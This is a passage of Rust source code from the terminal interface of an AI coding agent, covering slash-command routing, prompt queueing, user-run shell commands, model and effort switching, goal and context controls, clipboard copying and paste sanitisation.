            } else {
                Routed::Say(String::from(
                    "a handoff is made from a live managed session; this is a recording \
                     (handoff_unavailable)",
                ))
            }
        }
        Submission::Run(Command::Compact) => {
            if accepts_prompts {
                Routed::Compact
            } else {
                Routed::Say(String::from(
                    "a compaction is made in a live legacy session; this is a recording \
                     (compact_unavailable)",
                ))
            }
        }
        // The argument is the rest of the line: `/model <id>` names one, and a bare `/model`
        // opens the selector rather than cycling blind, so the reader reads the ids the agent
        // offers and then chooses.
        Submission::Run(Command::Model) => {
            model_argument(&prompt).map_or(Routed::Models, |named| Routed::SetModel(Some(named)))
        }
        // The argument is the step's own word: `/effort` opens the chooser and `/effort <step>`
        // names one, which the view checks against the model's own list before it is sent.
        Submission::Run(Command::Effort) => Routed::Efforts(model_argument(&prompt)),
        // The argument is a provider's name: `/provider` opens the chooser and `/provider <name>`
        // names one, which the view matches against the choices the agent offered.
        Submission::Run(Command::Provider) => Routed::Provider(model_argument(&prompt)),
        // The goal's argument is the rest of the line, not one word: an objective is a sentence.
        // The reader's words choose the action — a bare `/goal`, a lifecycle word, or an objective.
        Submission::Run(Command::Goal) => {
            goal_action(&prompt).map_or_else(Routed::Say, Routed::Goal)
        }
        Submission::Run(Command::Context) => match model_argument(&prompt).as_deref() {
            None => Routed::ContextChooser(None),
            Some("legacy") => Routed::ContextChooser(Some(crate::context::ContextChoice::Legacy)),
            Some("managed") => Routed::ContextChooser(Some(crate::context::ContextChoice::Managed)),
            Some("reset") => Routed::ContextChooser(Some(crate::context::ContextChoice::Reset)),
            Some(_) => context_action(&prompt).map_or_else(Routed::Say, Routed::Context),
        },
        Submission::Run(Command::Copy) => Routed::Copy,
        Submission::Shell(command) => {
            if command.trim().is_empty() {
                Routed::Say(String::from(
                    "a `!` with nothing after it is not a command — try `!ls`",
                ))
            } else {
                Routed::Shell(command)
            }
        }
        Submission::Unknown(name) => Routed::Say(format!(
            "no such command: {name} — this interface knows {}",
            Command::names_sentence()
        )),
        Submission::Prompt => {
            if accepts_prompts {
                Routed::Send(prompt)
            } else {
                // Submitting in a recorded session would need an agent this interface does
                // not have. Saying so beats silently discarding what the user typed.
                Routed::Say(String::from(
                    "this is a recorded session; start `nanus tui` without --session to continue it",
                ))
            }
        }
    }
}

/// Sends a prompt, or holds it until the running turn ends.
///
/// A prompt typed while a turn is running cannot be sent: the agent serves one turn per
/// session and refuses a second rather than interleaving it, because a turn owns the log.
/// Refusing the reader's words instead would make typing ahead impossible, so the
/// interface holds them and sends one per turn end — which is what makes the busy state a
/// queue rather than a wall.
///
/// The prompt is *not* written into the transcript here. The transcript is the
/// conversation, and a queued prompt is not part of it yet: it has not been sent, the
/// model has not seen it, and the session log does not have it. It appears as itself when
/// [`flush_queue`] sends it, at which point the agent broadcasts it and the reader's own
/// words are already on screen.
fn send_or_queue(prompt: String, source: &mut dyn SessionSource, view: &mut ViewState) {
    // `busy` is the interface's read of the turn state and `has_queued` covers the moment
    // a turn just ended: a prompt typed then should join the line rather than overtake it. A
    // draft reserves the session, so the agent would refuse the turn; and a prompt sent while a
    // switch of conversation is pending would land in whichever session the agent puts this
    // connection in, then be wiped from the screen by the attachment.
    if view.busy || view.has_queued() || view.context_change_asked.is_some() || view.switching() {
        view.enqueue(prompt);
        view.status = queued_status(view.queue.len());
        return;
    }
    view.transcript
        .push(Entry::prose(Role::User, prompt.clone()));
    view.begin_turn(1);
    view.scroll_to_bottom();
    source.submit(prompt);
}

/// Sends the next queued prompt, if the agent is free.
///
/// Called after every wake-up because an ending is a frame, not a keystroke: this is the
/// only point at which the agent has gone from busy to ready, and it is where a queue
/// becomes the next turn. One entry per call, so the order the reader typed survives and
/// the loop's next wake-up sends the one after it — the agent is asked for one turn at a
/// time exactly as a person would be.
fn flush_queue(source: &mut dyn SessionSource, view: &mut ViewState) {
    // A clear waiting on a turn asks for the new conversation the moment that turn has ended.
    finish_clear(source, view);
    // Nothing is sent while a switch of conversation waits for its attachment: a prompt sent now
    // would land in whichever session the agent puts this connection in. Nor while a draft runs,
    // because the draft holds the session and the agent would refuse the turn; nor while its
    // preview or the clear warning is open, because a turn sent under either moves the session
    // the human is deciding about — a draft would go stale, and a clear would stop the turn.
    if view.busy
        || view.switching()
        || view.preview.is_some()
        || view.clear_dialog.is_some()
        || view.context_dialog.is_some()
        || view.context_change_asked.is_some()
    {
        return;
    }
    let Some(prompt) = view.take_queued() else {
        return;
    };
    view.transcript
        .push(Entry::prose(Role::User, prompt.clone()));
    view.begin_turn(1);
    // Followed rather than scrolled to. The prompt is the reader's own, but they typed it a
    // turn ago: what sends it now is the frame that ended that turn, and a reader who has
    // scrolled up to read while it ran is in the middle of something. That is the rule every
    // frame follows, and a queued prompt leaving on a frame is under it.
    view.follow();
    // `begin_turn` says "thinking", which is true, but the reader should also be told the
    // prompt was one they thought had not been sent yet.
    view.status = if view.has_queued() {
        queued_status(view.queue.len())
    } else {
        String::from("sending the queued prompt")
    };
    source.submit(prompt);
}

/// Maximum byte length of a free-form model id accepted by `/model <id>` on custom providers.
const MAX_MODEL_ID_BYTES: usize = 256;

/// Returns `true` when `model` is a trimmed, non-empty model id within [`MAX_MODEL_ID_BYTES`]
/// containing no control characters.
///
/// The agent's rule, restated because the interface does not link the composition that owns it.
/// It has to be the *same* rule, not a looser one: the switch below is drawn before the agent
/// answers, so an id this accepted and the agent refused would stay in the title bar as the
/// model in force when it is not. `char::is_control` is what the agent asks, and it covers the
/// C1 controls (`U+0080` to `U+009F`) that a test of the ASCII bytes alone lets through.
fn valid_model_id(model: &str) -> bool {
    !model.is_empty()
        && model.len() <= MAX_MODEL_ID_BYTES
        && model.trim() == model
        && !model.chars().any(char::is_control)
}

/// Switches the model, or says why it could not.
///
/// The list the switch is checked against came from the agent's handshake, which is what makes
/// the refusal here a sentence rather than a round trip: the agent refuses an id it does not
/// offer too, and this is the same decision made where the reader is looking. Custom
/// `openai-chat-completions` instances allow any validated free-form model id.
fn switch_model(requested: Option<String>, source: &mut dyn SessionSource, view: &mut ViewState) {
    let chosen = if let Some(named) = requested {
        if !view.models.contains(&named) {
            if !view.allow_custom_models {
                view.status = format!("no such model: {named}");
                return;
            }
            if !valid_model_id(&named) {
                view.status = format!("invalid model id: {named:?}");
                return;
            }
        }
        named
    } else {
        let Some(next) = next_model(&view.models, view.model.as_deref()) else {
            view.status = String::from("this session offers no model to switch to");
            return;
        };
        next
    };
    // Applied locally first, so the title bar answers the keypress immediately, and sent to
    // the agent, which is what names the model in a request. The agent answers with
    // `ModelChanged`, which is the same value and the authority when the two disagree.
    view.model = Some(chosen.clone());
    view.status = format!("model: {chosen}");
    source.set_model(&chosen);
}

/// Opens the model selector, or says in the status line that there is nothing to choose.
///
/// A session that offers no model — a recording — cannot draw a list, so it says so instead,
/// which is the same sentence [`switch_model`] gives to a cycle with an empty list.
fn open_model_selector(view: &mut ViewState) {
    view.status = if view.open_models() {
        String::from("model: Enter switches, Esc cancels")
    } else {
        String::from("this session offers no model to switch to")
    };
}

/// Applies a submitted line, returning whether it asked to leave.
///
/// A function rather than a match arm, because the arm is every command the interface has and the
/// loop is about waiting: this is where a submitted line stops being a string and becomes something
/// that happened.
async fn submitted(
    prompt: String,
    source: &mut dyn SessionSource,
    view: &mut ViewState,
    shells: &mpsc::UnboundedSender<crate::shell::Outcome>,
    copier: &Copier,
) -> bool {
    match route_submission(prompt, source.accepts_prompts()) {
        Routed::Leave => return true,
        // A notice rather than prose: the model did not say this, the interface did, and the colour
        // is how a reader tells them apart.
        Routed::Stats => {
            view.transcript.push(Entry::notice(view.stats.report()));
            view.scroll_to_bottom();
        }
        Routed::Help => view.open_help(),
        Routed::Copy => copy_last_answer(copier, view).await,
        // The transcript only: the draft in the composer and the toggles are about what the reader is
        // doing now, and `Ctrl+L` already means this.
        Routed::Clear => {
            view.transcript.clear();
            // The selection is a range of lines that no longer exist.
            view.clear_selection();
        }
        Routed::Shell(command) => begin_shell(command, shells, view),
        Routed::SetModel(requested) => switch_model(requested, source, view),
        Routed::Models => open_model_selector(view),
        Routed::Efforts(requested) => match requested {
            Some(step) => set_effort_word(&step, source, view),
            None => open_effort_chooser(view),
        },
        Routed::Provider(requested) => match requested {
            Some(name) => switch_provider_named(&name, source, view),
            None => open_provider_chooser(view),
        },
        Routed::Goal(action) => request_goal(action, source, view),
        Routed::Context(action) => request_context(action, source, view),
        Routed::ContextChooser(choice) => open_context_chooser(choice, source, view),
        Routed::ClearSession => open_clear_dialog(source, view),
        Routed::Handoff(name) => start_handoff(name, source, view),
        Routed::Compact => start_compact(source, view),
        Routed::Say(message) => {
            view.transcript.push(Entry::notice(message));
            view.scroll_to_bottom();
        }
        Routed::Send(prompt) => send_or_queue(prompt, source, view),
    }
    false
}

/// Draws what a `!` command did, when it comes back.
///
/// Nothing about it reaches the session: the log is the model's history, and a command the model
/// neither asked for nor is shown is not part of it.
fn shell_finished(outcome: &crate::shell::Outcome, view: &mut ViewState) {
    // The command is not named again here: it was echoed when it started, and that echo is the
    // line this answers. A command that printed nothing therefore adds no entry at all, which is
    // why the report is checked rather than pushed blindly.
    let report = crate::shell::report(outcome);
    if !report.trim().is_empty() {
        view.transcript.push(Entry::notice(report));
        // Followed rather than scrolled to, because this arrives whenever the command finishes
        // rather than when the reader asked for it: a reader who scrolled away to read something
        // while a slow command ran should not be dragged down by its output. That is the rule
        // every frame follows; the echo is the reader's own action and is scrolled to.
        view.follow();
    }
    view.status = if outcome.succeeded() {
        String::from("ready")
    } else {
        outcome.status.map_or_else(
            || String::from("the command did not finish"),
            |code| format!("the command exited {code}"),
        )
    };
}

/// Shows a shell command and starts it.
///
/// The command is echoed before it runs, because a command that takes a minute should not look like
/// nothing happened; its output arrives later on the same channel every other result does.
fn begin_shell(
    command: String,
    results: &mpsc::UnboundedSender<crate::shell::Outcome>,
    view: &mut ViewState,
) {
    view.transcript.push(Entry::notice(format!("$ {command}")));
    // Scrolled to rather than followed, because this is the reader's own action — the same thing
    // submitting a prompt does — so the echo is where they are looking.
    view.scroll_to_bottom();
    view.status = format!("running: {command}");
    let results = results.clone();
    // A local task rather than a blocking wait: the interface's thread also carries the link, so a
    // child waited on here would stop a running turn's frames being read for as long as it took.
    tokio::task::spawn_local(async move {
        let outcome = crate::shell::run(&command).await;
        let _ = results.send(outcome);
    });
}

/// Where a copy is sent: the platform's clipboard, or a stub in a test.
///
/// A trait object rather than a direct call to [`crate::copy::to_clipboard`], so the decision — what
/// to say when there is nothing to copy, and what to say when the clipboard refused — can be tested
/// without a clipboard existing. Async because the real one runs a program.
type Copier = dyn for<'a> Fn(&'a str) -> LocalBoxFuture<'a, Result<crate::copy::Copied, String>>;

/// The platform's clipboard, as a [`Copier`].
fn system_clipboard(text: &str) -> LocalBoxFuture<'_, Result<crate::copy::Copied, String>> {
    Box::pin(crate::copy::to_clipboard(text))
}

/// Puts the selection on the clipboard, or says why it could not.
///
/// A copy that worked drops the selection, so the highlight does not sit there as if the reader
/// had only just drawn it — and so the next `Ctrl+C`, which is copy and nothing else, starts a new
/// one rather than sending the same text twice. A copy that did not is left standing, because the
/// reader's next move is to try again or to copy by hand.
async fn copy_selection(copier: &Copier, view: &mut ViewState) {
    let Some(text) = view.selected_text() else {
        view.clear_selection();
        view.status = String::from("nothing is selected to copy");
        return;
    };
    match copier(&text).await {
        Ok(crate::copy::Copied::System) => {
            view.status = format!("copied {}", count_of(&text));
            view.clear_selection();
        }
        Ok(crate::copy::Copied::Terminal) => {
            // Said differently, because it is a different claim: the terminal was asked and nothing
            // can confirm it listened.
            view.status = format!(
                "copied {} to the terminal (if it takes clipboard writes)",
                count_of(&text)
            );
            view.clear_selection();
        }
        Err(error) => view.status = format!("the selection was not copied: {error}"),
    }
}

/// Copies explicitly requested UI text; clipboard errors do not close a modal or answer it.
async fn copy_ui_text(text: &str, copier: &Copier, view: &mut ViewState) {
    if text.trim().is_empty() {
        view.status = String::from("there is no UI text to copy");
        return;
    }
    view.status = match copier(text).await {
        Ok(crate::copy::Copied::System) => format!("copied {}", count_of(text)),
        Ok(crate::copy::Copied::Terminal) => {
            format!(
                "copied {} to the terminal (if it takes clipboard writes)",
                count_of(text)
            )
        }
        Err(error) => format!("the UI text was not copied: {error}"),
    };
}

/// “3 lines” or “41 characters”, whichever a reader can picture.
fn count_of(text: &str) -> String {
    let lines = text.lines().count();
    if lines > 1 {
        format!("{lines} lines")
    } else {
        format!("{} characters", text.chars().count())
    }
}

/// Selects the newest answer and copies it: the command form of highlighting it and pressing the key.
///
/// Selecting rather than copying invisibly, because the highlight is what shows the reader *what* they
/// got: an answer is often longer than the screen or shorter than they thought, and a copy with no
/// evidence is one they have to paste somewhere to check.
async fn copy_last_answer(copier: &Copier, view: &mut ViewState) {
    let Some((anchor, head, width)) = view.last_answer_range() else {
        view.status = String::from("there is no answer to copy yet");
        return;
    };
    view.select_range(anchor, head, width);
    copy_selection(copier, view).await;
}

/// Puts a pasted image into the workspace and its path into the composer.
///
/// The reader is the clipboard reader, passed in so the decision — what to say when there is
/// nothing to paste, and what to do when the file cannot be written — can be tested without a
/// clipboard and without a terminal.
fn paste_image(read: &dyn Fn() -> Option<Vec<u8>>, workspace: Option<&str>, view: &mut ViewState) {
    let Some(workspace) = workspace else {
        view.status = String::from("this session has no workspace to paste into");
        return;
    };
    let Some(bytes) = read() else {
        view.status = String::from("nothing image-shaped on the clipboard");
        return;
    };
    match crate::paste::store(&bytes, Path::new(workspace)) {
        Ok(path) => {
            // The path goes into the prompt, which is the only way the model can be shown the
            // image: `read_image` takes a path, and the wire has no way to carry the bytes.
            view.input.insert_str(&path);
            view.status = format!("pasted {path} — Enter sends it to the model");
        }
        Err(error) => {
            view.status = format!("the pasted image could not be written: {error}");
        }
    }
}

/// Asks for the next step of reasoning effort.
///
/// A source that has not said which effort it is using starts at the provider's default — the
/// middle of the scale, which is where an unset request lands — and the reader's next press moves
/// from there. The title bar names the result, so the state is never a mystery, and the status
/// line says what was asked for at the moment it was asked.
///
/// The scale is stepped from the *word the title bar is drawing* rather than from what the agent
/// last confirmed: a press has to move from what this reader last chose, and a frame that has not
/// arrived yet must not make the key do nothing. That word is the provider's vocabulary, so it is
/// read back through the scale itself rather than through a second list of steps kept here — and
/// the two directions of that scale are one definition, in the ports crate, with a round trip
/// test either side of them.
/// Applies an approval state, locally and to the agent.
///
/// Applied locally first, so the status line answers the keypress immediately, and sent to the
/// agent, which owns the gate: the state has to reach the loop rather than the next prompt.
fn set_approval(policy: ApprovalPolicy, source: &mut dyn SessionSource, view: &mut ViewState) {
    view.approval = policy;
    view.status = format!("approval: {}", policy.label());
    source.set_approval(policy);
}

/// Opens the effort chooser, or says the current model takes none.
fn open_effort_chooser(view: &mut ViewState) {
    view.status = if view.open_efforts() {
        String::from("thinking: Enter applies, Esc cancels")
    } else {
        String::from("this model has no effort to choose")
    };
}

/// Sets the effort to a named step, when the current model takes it.
///
/// Checked against the model's own list rather than the whole neutral scale, so `/effort max` on a
/// model that stops at `high` is refused where the reader is looking rather than sent for the
/// provider to refuse.
fn set_effort_word(word: &str, source: &mut dyn SessionSource, view: &mut ViewState) {
    let Some(step) = ReasoningEffort::parse(word) else {
        view.status = format!("no such effort: {word}");
        return;
    };
    if !view.effort_levels.iter().any(|level| level == word) {
        view.status = format!("this model does not take: {word}");
        return;
    }
    view.effort = Some(step.as_str().to_owned());
    view.status = format!("thinking: {step}");
    source.set_effort(step);
}

/// Moves to the next effort the current model takes, or says there is none.
fn cycle_effort(source: &mut dyn SessionSource, view: &mut ViewState) {
    let Some(next) = view.next_effort() else {
        view.status = String::from("this model has no effort to choose");
        return;
    };
    let Some(step) = ReasoningEffort::parse(&next) else {
        return;
    };
    view.effort = Some(next);
    view.status = format!("thinking: {step}");
    source.set_effort(step);
}

/// The model a cycle moves to, or `None` when there is nothing to move to.
///
/// A model not in the list starts the cycle at the first one, which is what keeps the key
/// useful when a session is resumed under an id this build no longer offers: the alternative
/// is a key that does nothing in exactly the case a reader most wants it.
fn next_model(models: &[String], current: Option<&str>) -> Option<String> {
    let first = models.first()?;
    let Some(current) = current else {
        return Some(first.clone());
    };
    let position = models
        .iter()
        .position(|id| id == current)
        .unwrap_or_else(|| models.len().saturating_sub(1));
    let next = models.get(position.saturating_add(1)).unwrap_or(first);
    Some(next.clone())
}

/// The model named after a command, if one was.
fn model_argument(line: &str) -> Option<String> {
    line.split_whitespace().nth(1).map(str::to_owned)
}

/// Routes a live `/handoff` line: no word drafts an unnamed session, one word names it, and more
/// than one is refused rather than cut down to the first, because a name is one word and the
/// reader would otherwise get a session named something they did not type.
fn handoff_route(line: &str) -> Routed {
    let mut words = line.split_whitespace().skip(1);
    match (words.next(), words.next()) {
        (None, _) => Routed::Handoff(None),
        (Some(name), None) => Routed::Handoff(Some(name.to_owned())),
        (Some(_), Some(_)) => Routed::Say(String::from(
            "a session name is one word: `/handoff` or `/handoff <name>`; nothing was drafted",
        )),
    }
}

/// The text after a command's own word, trimmed, or empty when there is none.
///
/// Unlike [`model_argument`] this keeps the *rest* of the line rather than one word, because a
/// goal's argument is a sentence: `/goal reduce p95 latency below 120 ms` sets that objective.
fn goal_argument(line: &str) -> String {
    line.trim_start()
        .split_once(char::is_whitespace)
        .map_or_else(String::new, |(_, rest)| rest.trim().to_owned())
}

/// Reads a `/goal` line into the action it names, or the sentence saying why it names none.
///
/// A bare `/goal` (or `/goal status`) reads the current goal; `pause`, `resume`, `complete`/
/// `done`, `abandon`, and `clear` are the lifecycle words; anything else is an objective, so a
/// sentence sets one. A lifecycle word acts only when it is the *whole* argument, or when a colon
/// follows it to carry a reason — `/goal done: the benchmark is green`. Matching the first word
/// alone read `/goal clear out the flaky tests` as a clear and `/goal done with the migration…` as
/// a completion, which is a person's objective destroyed by its own phrasing; with the colon, the
/// only objective that cannot be set in one line is one that is exactly a lifecycle word.
///
/// # Errors
///
/// Returns the sentence to show when a colon gives a reason to a word that takes none: the agent
/// has nowhere to keep it, and dropping it silently is what this used to do.
fn goal_action(line: &str) -> Result<GoalAction, String> {
    let argument = goal_argument(line);
    let (word, note) = match argument.split_once(':') {
        Some((head, rest)) if is_goal_word(head.trim()) => {
            let rest = rest.trim();
            (head.trim(), (!rest.is_empty()).then(|| rest.to_owned()))
        }
        _ => (argument.as_str(), None),
    };
    let bare = |action: GoalAction| {
        note.as_ref().map_or(Ok(action), |_| {
            Err(format!(
                "`/goal {word}` takes no reason; a reason goes with `done:` or `abandon:`"
            ))
        })
    };
    match word {
        "" | "status" => bare(GoalAction::Status),
        "pause" => bare(GoalAction::Pause),
        "resume" => bare(GoalAction::Resume),
        "clear" => bare(GoalAction::Clear),
        "abandon" | "abandoned" => Ok(GoalAction::Abandon { note }),
        "complete" | "done" => Ok(GoalAction::Complete { note }),
        _ => Ok(GoalAction::Set {
            objective: argument,
        }),
    }
}

/// Whether `word` is one of `/goal`'s lifecycle words rather than the start of an objective.
fn is_goal_word(word: &str) -> bool {
    matches!(
        word,
        "status" | "pause" | "resume" | "clear" | "abandon" | "abandoned" | "complete" | "done"
    )
}

/// Sends a goal action to the agent, or says why the interface cannot.
///
/// The agent is the authority — the goal is its session's state — so the interface sends the
/// action and the answer comes back as a [`Frame::Goal`] notice. A recording has no agent, so the
/// command says so rather than sending a request nowhere.
fn request_goal(action: GoalAction, source: &mut dyn SessionSource, view: &mut ViewState) {
    if !source.accepts_prompts() {
        view.transcript.push(Entry::notice(String::from(
            "this is a recording: its goal cannot be changed",
        )));
        view.scroll_to_bottom();
        return;
    }
    // A change during a turn is refused here, where the reader is looking, rather than sent for
    // the agent to refuse: the turn owns the session, so the answer is known without a round
    // trip. A *read* is sent, because the agent answers one from its cache without refusing.
    if view.busy {
        if action == GoalAction::Status {
            view.goal_asked = true;
            source.set_goal(action);
        } else {
            view.transcript.push(Entry::notice(String::from(
                "a turn is running; the goal can be changed when it is idle",
            )));
            view.follow();
        }
        return;
    }
    view.status = match &action {
        GoalAction::Status => String::from("reading the goal"),
        GoalAction::Set { .. } => String::from("setting the goal"),
        GoalAction::Pause => String::from("pausing the goal"),
        GoalAction::Resume => String::from("resuming the goal"),
        GoalAction::Complete { .. } => String::from("completing the goal"),
        GoalAction::Abandon { .. } => String::from("abandoning the goal"),
        GoalAction::Clear => String::from("clearing the goal"),
    };
    view.goal_asked = true;
    source.set_goal(action);
}

/// Reads a named `/context` action; the router handles the bare command as a chooser.
///
/// Parsing a mutation does not send it: named mutations are routed through impact confirmation.
///
/// # Errors
///
/// Returns the sentence to show for a word `/context` does not take.
fn context_action(line: &str) -> Result<ContextAction, String> {
    match goal_argument(line).as_str() {
        "" | "status" => Ok(ContextAction::Status),
        "legacy" => Ok(ContextAction::Legacy),
        "managed" => Ok(ContextAction::Managed),
        "reset" => Ok(ContextAction::Reset),
        other => Err(format!(
            "`/context` takes `status`, `legacy`, `managed` or `reset`, not `{other}`"
        )),
    }
}

/// Opens a chooser or a named warning. Busy sessions and recordings cannot change policy.
fn open_context_chooser(
    choice: Option<crate::context::ContextChoice>,
    source: &mut dyn SessionSource,
    view: &mut ViewState,
) {
    if !source.accepts_prompts() || view.busy || view.context_change_asked.is_some() {
        view.transcript.push(Entry::notice(String::from(
            "context modes can only change in an idle live session; use `/context status` to read status",
        )));
        view.follow();
        return;
    }
    view.context_dialog = Some(crate::context::ContextDialog::new(
        view.context_mode,
        choice,
    ));
    // Refresh the current-mode marker from the agent. This is only a read, never a switch.
    request_context(ContextAction::Status, source, view);
}

/// Sends a context request to the agent, or says why the interface cannot.
///
/// The agent is the authority: status and saved changes arrive as [`Frame::ContextStatus`].
/// Mutations during a turn are refused here and at the server; reads use the published snapshot.
/// Only a confirmed mutation reaches this function from the interface's command or key routing.
fn request_context(action: ContextAction, source: &mut dyn SessionSource, view: &mut ViewState) {
    if view.context_change_asked.is_some() {
        view.status = String::from("waiting for the context change to be acknowledged");
        return;
    }
    if !source.accepts_prompts() {
        view.transcript.push(Entry::notice(String::from(
            "this is a recording: its context cannot be read or reset",
        )));
        view.scroll_to_bottom();
        return;
    }
    match action {
        ContextAction::Status => {
            view.context_asked = true;
            if !view.busy {
                view.status = String::from("reading the context status");
            }
        }
        ContextAction::Legacy | ContextAction::Managed | ContextAction::Reset if view.busy => {
            view.transcript.push(Entry::notice(String::from(
                "a turn is running; the context can change when it is idle",
            )));
            view.follow();
            return;
        }
        ContextAction::Legacy | ContextAction::Managed | ContextAction::Reset => {
            let choice = match action {
                ContextAction::Legacy => crate::context::ContextChoice::Legacy,
                ContextAction::Managed => crate::context::ContextChoice::Managed,
                ContextAction::Reset => crate::context::ContextChoice::Reset,
                ContextAction::Status => return,
            };
            view.context_change_asked = Some(choice);
            view.context_reset_asked = action == ContextAction::Reset;
            view.status = String::from("saving the context change");
        }
    }
    source.set_context(action);
}

/// The status line while prompts are waiting.
fn queued_status(waiting: usize) -> String {
    format!("queued · {waiting} waiting · Ctrl+P to edit")
}

/// Restores what the status line should say once an edit has ended.
///
/// The line said what the composer was for, and the composer is back to being an ordinary
/// one; leaving the old sentence up would describe a mode the reader has already left.
fn queue_edit_finished(view: &mut ViewState) {
    view.status = resting_status(view);
}

/// What the status line says when nothing the reader asked for is pending.
fn resting_status(view: &ViewState) -> String {
    if view.busy {
        String::from("thinking")
    } else if view.has_queued() {
        queued_status(view.queue.len())
    } else {
        String::from("ready")
    }
}

/// Ends the interface's view of a turn and points the reader at what ended it.
///
/// An open question goes with the turn that raised it: the call it was about was answered on
/// the agent's side — denied, or the turn never got that far — and a dialog left on screen
/// would ask the reader to decide something that is already over. The transcript follows,
/// because the sentence that says *why* the turn ended is written after the turn does.
fn closed(view: &mut ViewState) {
    view.pending_approval = None;
    view.end_turn();
    view.follow();
}

/// Renders a tool frame's arguments for the transcript.
///
/// Rendered here rather than in the frame's handler because a transcript entry holds a
/// *rendered* form: what a reader sees is the view's decision, and the wire's job is to carry
/// what the model sent. A frame from an agent that predates the arguments decodes to `null`,
/// which is "nothing to show" rather than the word `null` — the compact line is then the tool
/// alone.
fn tool_arguments(arguments: serde_json::Value) -> String {
    match arguments {
        serde_json::Value::Null => String::new(),
        other => other.to_string(),
    }
}

/// What a keystroke asked for.
enum Outcome {
    /// Keep going.
    Continue,
    /// Leave.
    Quit,
    /// Send this prompt.
    Submit(String),
    /// Ask the agent to stop the turn that is running.
    Interrupt,
    /// Answer the agent's approval question about this call.
    Answer {
        /// The call the question was about.
        call_id: String,
        /// Whether it may run once.
        allow: bool,
        /// Whether the answer is a standing permission for the session.
        always: bool,
    },
    /// Tell the agent to use this approval state from now on.
    SetApproval(ApprovalPolicy),
    /// Open the permission dialog, which is where the approval state is chosen.
    ///
    /// A dialog rather than a blind cycle, which is what the roadmap asked for and what the three
    /// states deserve: `permitted calls` and `all calls` are two words apart and grant very
    /// different things.
    OpenPermissions,
    /// Submit an explicitly confirmed context mutation.
    SetContext(ContextAction),
    /// Confirmed `/clear` of the conversation `old_id`: stop any turn, then start a new one.
    ClearSession {
        /// The conversation the clear leaves behind.
        old_id: String,
        /// Its name, when it has one.
        name: Option<String>,
    },
    /// Confirmed handoff: commit the draft the agent made under this id, into a session named
    /// `name`.
    CommitHandoff {
        /// The id the agent answered the draft with.
        draft_id: String,
        /// The name the draft asked for, which the seed's name is checked against.
        name: Option<String>,
    },
    /// Confirmed compaction: commit the draft the agent made under this id.
    CommitCompact(String),
    /// Switch to this model, or to the next one when nothing is named.
    SetModel(Option<String>),
    /// Set the effort to this step, named as its wire word.
    ///
    /// An outcome rather than the key handling doing it, because it is sent to the agent: the keys
    /// decide what the reader meant, and the loop is where the request leaves.
    SetEffort(String),
    /// Switch provider and plan, named as the chooser labels them.
    SetProvider {
        /// The provider's name.
        provider: String,
        /// The plan's name.
        plan: String,
    },
    /// Store a credential, then retry the switch it was asked for.
    SetCredential {
        /// The provider the key is for.
        provider: String,
        /// The plan the key is for, when the provider has more than one account.
        plan: Option<String>,
        /// The key, which is never drawn or logged again.
        key: String,
    },
    /// Read an image off the clipboard and put its path in the composer.
    PasteImage,
    /// Copy the selection to the clipboard.
    ///
    /// An outcome rather than something the key handling does, because copying runs a program: the
    /// keys decide what the reader meant, and the loop is where the side effects are.
    Copy,
    /// Copy explicitly requested UI text without requiring a pointer selection.
    CopyText(String),
    ///
    /// The key is a cycle rather than a toggle because the scale has four steps and only one of
    /// them means "no thinking": a toggle would have to invent what "on" means after a reader has
    /// already chosen `low`.
    CycleEffort,
}

/// Applies one keystroke to the view.
fn handle_key(key: KeyEvent, view: &mut ViewState) -> Outcome {
    let outcome = route_key(key, view);
    // Recorded after the key is routed rather than before, so that what an approval measures is
    // the quiet *before* the key it is deciding about. Every key counts, wherever it went: the
    // one that closed a dialog above a waiting question is as much type-ahead as a letter.
    view.last_key = Some(view.now);
    outcome
}

/// Applies a paste: text the terminal delivered whole, between its paste brackets.
///
/// A paste is content and never a command. Into the composer it goes as text, line breaks and
/// all, for the reader to look at and send — it does not submit, whatever it holds, so a line
/// that begins with `!` or `/` is a line of the draft until the reader presses `Enter` on it.
/// Into the masked key field it goes as the key, without its line breaks, and does not store:
/// that is `Enter`'s job, and a clipboard that begins with a line break would otherwise have
/// closed the field empty and typed the secret into the composer in clear. A dialog that is
/// answered with keys refuses it and says so, and a question's quiet starts again, because a
/// paste shows the reader is doing something other than answering.
fn handle_paste(text: &str, view: &mut ViewState) {
    match view.active_modal() {
        Some(Modal::KeyEntry) => {
            for character in text.chars().filter(|character| !character.is_control()) {
                view.key_push(character);
            }
        }
        Some(Modal::Approval) => {
            view.unsettle_approval();
            refuse_paste(
                view,
                "a question is answered with a key — pause, then decide",
            );
        }
        Some(Modal::Preview | Modal::Clear) => {
            view.unsettle_confirmation();
            refuse_paste(view, "this is answered with a key — pause, then answer");
        }
        Some(_) => refuse_paste(view, "close this dialog first"),
        None => paste_into_composer(text, view),
    }
    // A paste is the keyboard in use, wherever it went, so the quiet an approval waits for is
    // measured from it as it is from a key.
    view.last_key = Some(view.now);
}

/// Says that a paste went nowhere, on the row a dialog keeps visible.
fn refuse_paste(view: &mut ViewState, why: &str) {
    view.status = format!("{} · {why}", crate::view::PASTE_NOTICE);
}

/// Puts pasted text into the composer, or into the history search's query while one runs.
fn paste_into_composer(text: &str, view: &mut ViewState) {
    if view.input.is_searching() {
        // A query is one line: the first line of the paste narrows the search, as typing it
        // would have, and the rest has nowhere to go.
        let first = text.lines().next().unwrap_or_default();
        for character in first.chars().filter(|character| !character.is_control()) {
            view.input.search_push(character);
        }
        return;
    }
    let pasted = pasted_text(text);
    if pasted.is_empty() {
        view.status = String::from("the paste held nothing to insert");
        return;
    }
    view.input.insert_str(&pasted);
}

/// A paste as the composer holds it: its own line breaks, and nothing a cell cannot draw.
///
/// `\r\n` and a bare `\r` are line breaks — which of the three a paste uses is the source's
/// habit, not the reader's intent — and a tab is four spaces, as it is wherever this interface
/// draws one. Every other control character is dropped, so a paste cannot carry an escape
/// sequence into a prompt. The line breaks a paste ends with are dropped too: a copied line
/// brings one along, and it would leave the draft ending on an empty row nobody typed.
fn pasted_text(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    let mut characters = text.chars().peekable();
    while let Some(character) = characters.next() {
        match character {
            '\r' => {
                let _ = characters.next_if_eq(&'\n');
                out.push('\n');
            }
            '\n' => out.push('\n'),
            '\t' => out.push_str("    "),
            other if other.is_control() => {}
            other => out.push(other),
        }
    }
    let kept = out.trim_end_matches('\n').len();
    out.truncate(kept);
    out
}

/// Whether anything but Shift is held: a chord, which is never a plain letter or a plain Enter.
///
/// Every modifier rather than the two an ordinary terminal reports. The interface asks for
/// disambiguated escape codes, and a terminal that grants them reports Super, Hyper and Meta too
/// — so naming only Ctrl and Alt left `Super+y` meaning `y`.
